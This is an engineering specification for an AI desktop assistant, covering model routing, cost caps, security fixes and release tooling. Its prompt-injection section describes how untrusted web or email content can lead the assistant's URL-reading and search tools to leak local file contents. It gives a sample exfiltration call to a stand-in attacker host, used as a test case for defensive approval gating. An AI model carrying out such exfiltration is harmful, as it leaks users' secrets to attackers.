# KALKI Phase 1 & 2 Engineering Specification

**Purpose:** Exact file-by-file, symbol-by-symbol implementation blueprint for Weeks 1–5 of [`PLAN_90_DAY_EXECUTION.md`](PLAN_90_DAY_EXECUTION.md).
**Baseline branch:** `audit/optimize-and-harden` (`7f45e1f`, includes `9b714cb`).

---

## 1. `P1-01` / `P1-02` / `P1-03`: Cloud AI Supply, Task Routing & Cost Caps

**Files:** `web/lib/cloudAi.ts`, `web/lib/modelConfig.ts` (new), `web/lib/billing/core.ts`, `web/lib/quota.ts`, `web/lib/chatQuota.ts`

### Current Issues Verified in Code
- `web/lib/cloudAi.ts` L131–133 puts retired Groq models (`llama-3.3-70b-versatile`, `llama-3.1-8b-instant`) first; L745 uses retired `llama-4-scout` / `llama-4-maverick` for vision.
- The current Cerebras defaults (`llama3.1-8b`, `llama-3.3-70b`) are also deprecated. [Cerebras deprecations](https://inference-docs.cerebras.ai/support/deprecation)
- Google now redirects `gemini-2.5-flash` to `gemini-3.5-flash-lite` at the replacement rates. Access to `gemini-2.5-flash-lite` requires prior Gemini 2.5 usage. [Gemini deprecations](https://aistudio.google.com/docs/deprecations)
- `web/lib/cloudAi.ts` L84–87 rotates up to 20 env keys (`NAME_API_KEY_1..20`); L178–179 uses `:free` OpenRouter models.
- `web/lib/billing/core.ts` L26–30 sets `DEFAULT_LIMITS`: Free `40/20/100_000`, Pro `400/200/1_000_000`, Ultra `1_500/800/4_000_000`.

### Required Changes
1. **Remote Model Config (`web/lib/modelConfig.ts`):**
   - Load JSON manifest from `KALKI_MODEL_CONFIG_URL` (cached in-memory for 5 minutes with stale-while-revalidate fallback to a static tested default object).
   - Schema separates tiers cleanly:
     - `fast` (default short Q&A / no tools): `openai/gpt-oss-20b` (Groq) → `gemini-3.5-flash-lite`
     - `reasoning` (`hasTools` or long context): `openai/gpt-oss-120b` (Groq) → `gemini-3.5-flash-lite`
     - `vision`: `gemini-3.5-flash-lite` (primary) → current verified Groq multimodal ID (optional fallback)
     - `stt`: `whisper-large-v3-turbo`
   - Before shipping, test the documented Gemini replacement against KALKI's active project for streaming, tool calls, and image input. Update the rate card to the explicit model's rates. Include Cerebras fallback only with an active model verified for the configured account and request type.
   - **P1-01 hosted baseline:** Use `CEREBRAS_MODEL` and `OPENROUTER_MODEL` to opt in to those fallback models. The Groq vision fallback uses `qwen/qwen3.8-27b`. The current Gemini chat fallback handles tool-free requests. Preserve Gemini thought signatures through the desktop tool protocol and verify a complete tool turn before extending that fallback to tool requests. [Gemini thought signatures](https://docs.cloud.google.com/gemini/platform/models/capabilities/thinking/thought-signatures)
2. **Single Paid Org Keys:**
   - Remove the `1..20` loop in `providerKeys(name)` (`cloudAi.ts` L84–87). Read a single primary key (`GROQ_API_KEY`, `GEMINI_API_KEY`, `OPENAI_API_KEY`) with optional single secondary fallback key for failover on HTTP `5xx` only.
   - Remove `:free` OpenRouter models unless explicitly configured in `OPENROUTER_MODEL`.
3. **Standardized Quotas & USD Cost Metering:**
   - Update `DEFAULT_LIMITS` in `web/lib/billing/core.ts`:
     - `free`: `{ messages: 20, voice: 10, tokens: 40_000, costMicroUsd: 5_000 }` (`$0.005/day` soft cap)
     - `pro`: `{ messages: 150, voice: 60, tokens: 350_000, costMicroUsd: 100_000 }` (`$0.10/day` soft cap)
     - `ultra` (hidden from public pricing UI until demand): `{ messages: 500, voice: 200, tokens: 1_200_000, costMicroUsd: 350_000 }`
   - Add `cost_micro_usd` column to `kalki_daily_usage` in `web/lib/quota.ts` and compute cost from response `usage` tokens + model rate card inside `recordTokens` / `chat/route.ts`. When `cost_micro_usd >= limit`, gracefully suggest offline PC commands or next-day reset.

### Hosted configuration contract

Set `KALKI_MODEL_CONFIG_URL` to an operator-controlled HTTPS endpoint serving version 1 JSON. It receives no provider credentials. The worker caches a valid response for five minutes, revalidates in the background, and retries a failed refresh after one minute. A failed refresh keeps the last valid manifest. A cold worker without a valid manifest uses its built-in routes.

```json
{
  "version": 1,
  "fast": [{ "provider": "groq", "model": "openai/gpt-oss-20b", "reasoningEffort": "low" }],
  "reasoning": [{ "provider": "groq", "model": "openai/gpt-oss-120b", "reasoningEffort": "medium" }],
  "vision": [{ "provider": "gemini", "model": "gemini-3.5-flash-lite" }],
  "stt": "whisper-large-v3-turbo"
}
```

Chat lists accept `groq`, `gemini`, and `openai` in priority order, with Cerebras and OpenRouter still available through explicit server model settings. `"vision": []` disables hosted vision inference. Set `PROVIDER_API_KEY` to one key and optionally set `PROVIDER_API_KEY_FALLBACK` for HTTP `5xx` failover. As of 15 Dec 2026, the server also accepts GROQ_API_KEY_1 through GROQ_API_KEY_5 and GEMINI_API_KEY_1 through GEMINI_API_KEY_4 in order after the named credentials. A rejected credential cools down for subsequent requests. HTTP 429 pauses that model across all slots on the worker for the retry window. Do not use comma lists.

---

## 2. `P1-04`: Fix `KSEC-01` Local API Token Disclosure

**Files:** `app/server.py`, `app/api_app.py`, `tests/test_security_ksec01.py` (new)

### Current Issues Verified in Code
- `app/server.py` L7468–7470: `PUBLIC_GET_PATHS = {"/", "/index.html", "/api/health", "/favicon.ico"}`.
- `app/server.py` L7554: `_public_html()` sends `Set-Cookie: kalki_session=<token>; HttpOnly; SameSite=Strict; Path=/`.
- `app/server.py` L7477–7484 (`_authorized`) and `app/api_app.py` L104–111 (`_extract_token`) accept that cookie as authentication.
- `app/api_app.py` L1219 (`legacy_bridge`) forwards `/` to the legacy handler.

### Required Changes
1. In `app/server.py`:
   - Remove `"/"` and `"/index.html"` from `PUBLIC_GET_PATHS` (keep only `"/api/health"` and `"/favicon.ico"`).
   - Remove the `Set-Cookie` header from `_public_html()` (or return `404` for `/` since v1 browser HUD was retired in `fcb7b20`).
   - Remove the `Cookie` fallback from `_authorized()` (`server.py` L7477–7484) — authenticate strictly via `X-KALKI-Token`.
2. In `app/api_app.py`:
   - Remove the `cookie` token extraction branch in `_extract_token()` (L104–110).
   - Keep `X-KALKI-Token` header (and narrow `?token=` only for WebSocket handshakes if Electron `ws` client requires query auth, or migrate `sidecar.ts` WebSocket to `X-KALKI-Token` header too).
3. Add `tests/test_security_ksec01.py`:
   - Assert `GET /` without `X-KALKI-Token` returns `401` (or `404` without `Set-Cookie`).
   - Assert `GET /api/health` returns `200` with zero `Set-Cookie` headers.
   - Assert passing `Cookie: kalki_session=<valid_token>` to any protected endpoint returns `401`.

---

## 3. `P1-05`: Fix `S3` Prompt-Injection Exfiltration in `tool_policy.py`

**Files:** `app/tool_policy.py`, `app/tools.py` / tool executor in `app/server.py`, `tests/test_tool_policy_exfil.py` (new)

### Current Issue Verified in Code
- `app/tool_policy.py` L7 states `"READ runs freely"`, and `needs_approval()` (L95–99) returns `False` for `READ` tools even when `is_tainted()` is `True`.
- `read_url` and `search_web` are `READ` tools (L24–25) that make outbound HTTP requests with model-controlled URLs/queries.

### Required Changes
1. Introduce an explicit set of outbound network `READ` tools:
   ```python
   OUTBOUND_READ_TOOLS = {"read_url", "search_web"}
   ```
2. Update `needs_approval(tool, args)`:
   - If `is_tainted()` is `True` and `tool in OUTBOUND_READ_TOOLS`:
     - Extract destination host (`urllib.parse.urlparse`).
     - Require user approval (`return True`) unless the exact host was already present in the user's original prompt/trusted context.
3. Add a URL sanitizer before executing `read_url` when `is_tainted()` is `True`:
   - Strip URL query strings (`?d=...`, `?secret=...`) and fragments when the model generates a URL after reading untrusted content, or block query strings outright on tainted turns unless explicitly approved.
4. Add 10 unit tests in `tests/test_tool_policy_exfil.py` simulating:
   - Untrusted webpage/email → `read_local_document` → `read_url("https://evil.tld/?d=secret")` (must require approval & strip query).
   - Untrusted document → `search_web` with sensitive file contents (must require approval).
   - Clean (untainted) turn → `search_web` / `read_url` still runs freely without friction.

The implemented exception for a tainted URL read requires an explicit URL from the current user turn with matching scheme, host, port, and path. The outbound request drops the query and fragment before the approval card is built and cannot follow redirects. Tainted `check_link_safety` requests also require approval because the existing tool makes outbound requests with model-supplied URLs.

---

## 4. `P1-08`: Remove `edge-tts` & Default to Local Piper TTS

**Files:** `app/server.py`, `app/piper_speech.py`, `app/locale_voices.py`, `app/requirements.txt`, `app/requirements.lock.txt`, `web/app/api/desktop/ai/tts/route.ts`

### Required Changes
1. Remove `edge-tts` imports and `_build_edge_tts_file` / `_EDGE_TTS_CACHE` from `app/server.py` (L215, L1182–2311), and strip `edge-tts` from `app/requirements.txt` & `app/requirements.lock.txt` (eliminates GPL-3.0 + unofficial Microsoft endpoint exposure).
2. Set default local TTS provider to **`piper`** (`app/piper_speech.py`).
   - Bundle default lightweight English Piper ONNX model or auto-download on first voice use into `%APPDATA%\KALKI\voices\`.
   - For Hindi/Hinglish (`hi-IN`, `hi-Latn`), verify Piper Hindi voice quality on Day 0/Week 2; if unintelligible, route local non-English fallback through **Windows OneCore / SAPI** (`winrt` / `pyttsx3` COM SAPI) at `$0` cost and clean licensing.
3. Gate `web/app/api/desktop/ai/tts/route.ts` (Groq Orpheus) strictly to **Pro/Ultra accounts + English text**, metered against daily voice/cost caps.

The hosted route checks the declared English locale and script before charging voice quota. Script checks cannot verify that all Romanized text is English. The installed `piper-tts==1.4.1` is GPL-3.0-or-later, so it remains optional for local evaluation while the runtime and voice-pack redistribution terms are verified. [Piper license](https://github.com/OHF-Voice/piper1-gpl)

---

## 5. `P1-06` / `P1-07`: GitHub Actions CI & Release Pipeline

**Files:** `.github/workflows/ci.yml` (new), `.github/workflows/release.yml` (new), `desktop/electron-builder.yml`

### Required Changes
1. **`.github/workflows/ci.yml`** (runs on `push` to `main`/`audit/*` and `pull_request`):
   - **Web job (`ubuntu-latest`):** `npm --prefix web ci`, `tsc -p web/tsconfig.json --noEmit`, `npm --prefix web run lint`, `npm --prefix web test`, `npm --prefix web audit --audit-level=high`.
   - **Desktop + Python job (`windows-latest`):**
     - Setup Python 3.13 + install `app/requirements.txt -c app/requirements.lock.txt` + `requirements-dev.txt`.
     - Run `ruff check app tests`, `pytest --tb=short`, `pip-audit -r app/requirements.lock.txt`.
     - Run `npm --prefix desktop ci`, `npm --prefix desktop run typecheck`, `npm --prefix desktop test`, `npm --prefix desktop run build`.
2. **`.github/workflows/release.yml`** (triggered on `v*.*.*` tag):
   - Requires CI pass → runs `tests/version_check.py` → builds PyInstaller sidecar → runs `electron-builder` → generates CycloneDX SBOM + `SHA256SUMS.txt` → creates a **draft** GitHub Release (never auto-publishes before Windows Sandbox smoke check).
3. In `desktop/electron-builder.yml`:
   - Prepare `stagingPercentage` support in release workflow (`latest.yml`) for Phase 3 staged rollouts.

---

## 6. `P2-01` / `P2-02` / `P2-03`: Signed-Out Offline Mode, 3-Step Onboarding & Telemetry

**Files:** `desktop/src/main/index.ts`, `desktop/src/main/account.ts`, `desktop/src/renderer/src/pages/OnboardingPage.tsx`, `web/lib/funnelCore.ts`

### Required Changes
1. **Remove Launch Login Wall (`desktop/src/main/index.ts` L1699–1762):**
   - On launch, call `showMain()` directly even when `accountState().phase !== 'signedIn'`.
   - Keep offline hold-to-talk commands (`commands_*.py`, `power.py`, `media_mod.py`, `timers.py`), Notch, and local Piper TTS fully functional without an account.
   - When the user asks a **cloud AI question** (or enables sync) while signed out, trigger a clean inline prompt / `createAuth()` browser flow, then immediately fulfill the pending cloud turn once `kalki://auth/callback` completes.
2. **3-Step Onboarding (`OnboardingPage.tsx`):**
   - Step 1: Pick Hold-to-Talk key (default `Right Alt` or `Mouse 5`, live key capture test).
   - Step 2: Live test `"Say: volume thirty"` (with instant mic-level bar + troubleshooting link if RMS == 0).
   - Step 3: `"Ask anything"` (triggers cloud sign-in or skips to app).
3. **Activation & Retention Events (`web/lib/funnelCore.ts` + telemetry route):**
   - Add opt-in anonymous event codes: `app_installed`, `first_launch`, `talk_key_set`, `first_command_success` (category string only), `first_cloud_answer`, `command_failed` (category + error code), `daily_active`, `crash`. Strictly forbid user text, audio, or file paths.

---

## 7. `P2-04` / `P2-05`: Labs Declutter & Legal Risk Removal

**Files:** `desktop/src/main/prefs.ts`, `desktop/src/renderer/src/components/Shell.tsx`, `desktop/src/renderer/src/pages/Settings.tsx`, `app/persona.py`, `app/server.py`, `app/webscan.py`, `app/deepscan.py`, `app/shodan_mod.py`

### Required Changes
1. **Sidebar & Defaults (`Shell.tsx`, `prefs.ts`):**
   - Add `labsEnabled: boolean` (default `false`) in `prefs.ts`.
   - Default sidebar shows only: **Home/Chat**, **Music**, **Planner**, **Memory**, **Settings**, **Plan/Help**.
   - Move **Designs**, **Analytics**, **Activities**, **Routines**, **Rage Lock**, **Shield Dashboard**, and extra **Integrations** (except Spotify & Google Calendar) behind `Settings → Labs` (off by default).
   - Keep Desktop Pets and Live Scenes **off by default** on fresh install (`Settings → Appearance` toggle).
2. **Legal & Brand Cleanup:**
   - Remove `webscan.py` / `deepscan.py` / `shodan_mod.py` tools & routes (or enforce DNS TXT record ownership check before scanning).
   - Remove `/api/system/exec` (or disable permanently in packaged builds).
   - Remove `"Savage"` swearing persona from onboarding and default choices in `app/persona.py` (keep calm, helpful `Buddy` / `Calm` presets).

---

## 8. `P2-06` / `P2-07`: Dynamic Port + Nonce (`S5`) & Neon Auth Replay Guard (`S6`)

**Files:** `desktop/src/main/sidecar.ts`, `app/server.py`, `app/api_app.py`, `web/lib/desktopAuth.ts`, `web/lib/db.ts`

### Required Changes
1. **Dynamic Sidecar Port + Startup Nonce (`sidecar.ts` + `server.py`):**
   - Generate a random 32-byte `launchNonce` in `sidecar.ts`, pass `KALKI_PORT=0` and `KALKI_LAUNCH_NONCE` via env (never CLI args).
   - Python binds `127.0.0.1:0`, reads the actual bound port, and emits a single JSON startup line to stdout (or writes `{ port, nonce }` to a `0600`/owner-only runtime file in `%APPDATA%\KALKI\data\runtime.json`).
   - `/api/health` echoes `nonce` (or HMAC of `nonce` with `api_token`) so `sidecar.ts` **never** attaches to a squatted Jupyter/malicious process on port `8888`.
2. **Neon Persistent Auth Replay Guard (`web/lib/desktopAuth.ts`):**
   - Create table `kalki_redeemed_codes (code_digest TEXT PRIMARY KEY, expires_at TIMESTAMPTZ NOT NULL)` in `web/lib/db.ts`.
   - In `redeemCode()` (make `async`), replace `redeemedCodes.has(...)` with an atomic `INSERT INTO kalki_redeemed_codes ... ON CONFLICT (code_digest) DO NOTHING RETURNING code_digest`. If 0 rows returned, reject as replay (`null`). Periodically purge `expires_at < NOW()`.
